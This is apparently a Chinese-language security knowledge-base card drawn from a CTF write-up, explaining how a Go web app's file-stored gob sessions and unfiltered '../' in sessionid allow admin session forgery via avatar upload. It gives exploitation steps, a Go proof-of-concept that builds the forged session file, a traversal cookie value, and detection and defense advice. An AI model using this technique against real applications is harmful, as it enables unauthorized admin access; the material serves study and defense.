---
id: web-golang-gob-session-file-forgery-avatar-upload-sessionid-traversal
title: Go 应用 session 以 gob 序列化存文件且 sessionid 未过滤 ../：在头像上传处上传伪造 gob session（username=admin, UID=1）文件，sessionid 带 ../ 指向它即伪造 admin
type: scenario
domain: web
path: web/golang
technique: go-gob-session-file-forgery-avatar-upload-sessionid-traversal
tags:
- web
- golang
- session
- gob
- path-traversal
- session-forgery
- file-upload
- auth-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:24+08:00'
  notes: 已对照原文核对：session 存文件 + sessionid 未过滤 ../ + 头像上传伪造 session 文件 → 伪造 admin 访问 /admin_panel，原文 exp（gob 编码 map{username:admin, UID:int64(1)} 写 test2.png）一致，卡内 PoC 为同义改写（hex.EncodeToString 改为 %x）；dedup 仅 related 无重复。
url: /docs/web/golang/web-golang-gob-session-file-forgery-avatar-upload-sessionid-traversal/
draft: false
kb_aliases:
- Go gob session 伪造
- sessionid ../ 路径穿越
- 头像上传伪造 session 文件
- gob 编码 admin session
- session 文件路径穿越
---

## 一句话结论

Go Web 应用把 session 以 `encoding/gob` 序列化内容存成本地文件、且 sessionid 直接拼文件路径却不过滤 `../` 时，只要存在“内容可控的文件上传点”（原文是头像上传），就能先用 Go 把 `map[interface{}]interface{}{"username":"admin","UID":int64(1)}` gob 编码成一个伪造 session 文件并上传，再把 sessionid 填成带 `../` 指向该上传文件的路径——服务端按 session 加载后即成为 admin。

## 原理

- **session 文件存储**：原文挑战的 session 存在本地文件中，内容是 Go 的 gob 编码（`encoding/gob` 序列化 `map[interface{}]interface{}`），字段含 `username`、`UID` 等业务身份字段。
- **sessionid 未过滤路径穿越**：服务端按 sessionid 拼 session 文件路径时没有对 `../` 做过滤（原文：sessionid 没有对 `../` 做过滤，称参考 CVE-2018-18925 的思路）→ sessionid 可以指向 session 目录之外的任意文件。
- **任意内容文件上传**：头像上传处可把任意字节原样写成文件（原文把 gob 数据写成的 `test2.png` 当头像上传）→ 攻击者可自造 session 文件内容。
- 两者结合：伪造 session 文件（上传）+ 带 `../` 的 sessionid 指向它 → 服务端把该文件当会话数据加载 → `username=admin` 生效；原文随后访问扫目录扫出的 `/admin_panel` 拿到 flag。
- 伪造 session 的 gob 内容由 Go 生成：对 map 每个 value 先 `gob.Register(v)`，再 `gob.NewEncoder(buf).Encode(obj)`。

## 触发条件

- Go Web 应用 session 存文件（gob 编码的 map/struct 内容），sessionid 可被攻击者改写且服务端不过滤 `../`（未用严格白名单的随机 ID 校验）。
- 存在攻击者内容可控、能原样落盘的文件上传点（原文为头像上传处）。
- 伪造 session 所需字段名与类型可推断（原文 `username`、`UID`）。

## 利用步骤

1. 扫描发现 `/admin_panel` 等管理入口；确认 session 为文件存储、sessionid 拼路径可注入 `../`。
2. 用 Go 写伪造 session：`map[interface{}]interface{}{"username":"admin","UID":int64(1)}` → gob 编码 → 存为图片文件（原文 `test2.png`）。
3. 在头像上传处上传该文件（内容为 gob 字节，文件名/扩展名按上传点要求）。
4. 把 cookie 的 sessionid 改成带 `../` 指向上传文件相对路径的值，携带请求 `/admin_panel`。
5. 服务端按该路径加载 session → 身份为 admin → 得到 flag。

## PoC

```go
// 生成伪造的 gob session 文件
package main

import (
    "bytes"
    "encoding/gob"
    "fmt"
    "io/ioutil"
)

func EncodeGob(obj map[interface{}]interface{}) ([]byte, error) {
    for _, v := range obj {
        gob.Register(v)
    }
    buf := bytes.NewBuffer(nil)
    err := gob.NewEncoder(buf).Encode(obj)
    return buf.Bytes(), err
}

func main() {
    var uid int64 = 1
    obj := map[interface{}]interface{}{"username": "admin", "UID": uid}
    data, err := EncodeGob(obj)
    if err != nil {
        fmt.Println(err)
    }
    err = ioutil.WriteFile("test2.png", data, 0777)
    if err != nil {
        fmt.Println(err)
    }
    fmt.Printf("%x\n", data)
}
```

```text
上传 test2.png 后：
Cookie: sessionid=../../<上传目录相对路径>/test2.png
GET /admin_panel
```

## 变体与关联

- 同类：`[[web-nodejs-session-file-store-signed-sessionid-path-traversal-session-forgery]]`（Node express-session + session-file-store 的 sessionid 路径穿越伪造 session，需拿到 secret 给 sessionID 签名、session 为 JSON 文件）；本卡是 Go gob 文件 session，靠上传点提供伪造文件。
- Go 其他 session 伪造：`[[web-golang-gorilla-sessions-empty-key-session-forgery]]`（gorilla/sessions 空 key 伪造 cookie）。
- 变体：session 结构换成 `map[string]interface{}`/struct 时换成对应 gob 类型编码；写文件点可用日志、缓存等其它内容可控文件。

## 检测与防御

- 检测：sessionid cookie 含 `../`、`..%2f`、`/`；上传目录中出现非图片内容（gob 二进制）且被当 session 加载；session 目录外出现会话文件读取。
- 防御：sessionid 只接受服务端生成的随机 ID 并在服务端查表（绝不拿用户输入拼路径）；session 文件放 webroot 外；上传内容校验（魔数/重编码图片）；给 session 加签名或换成熟会话库。
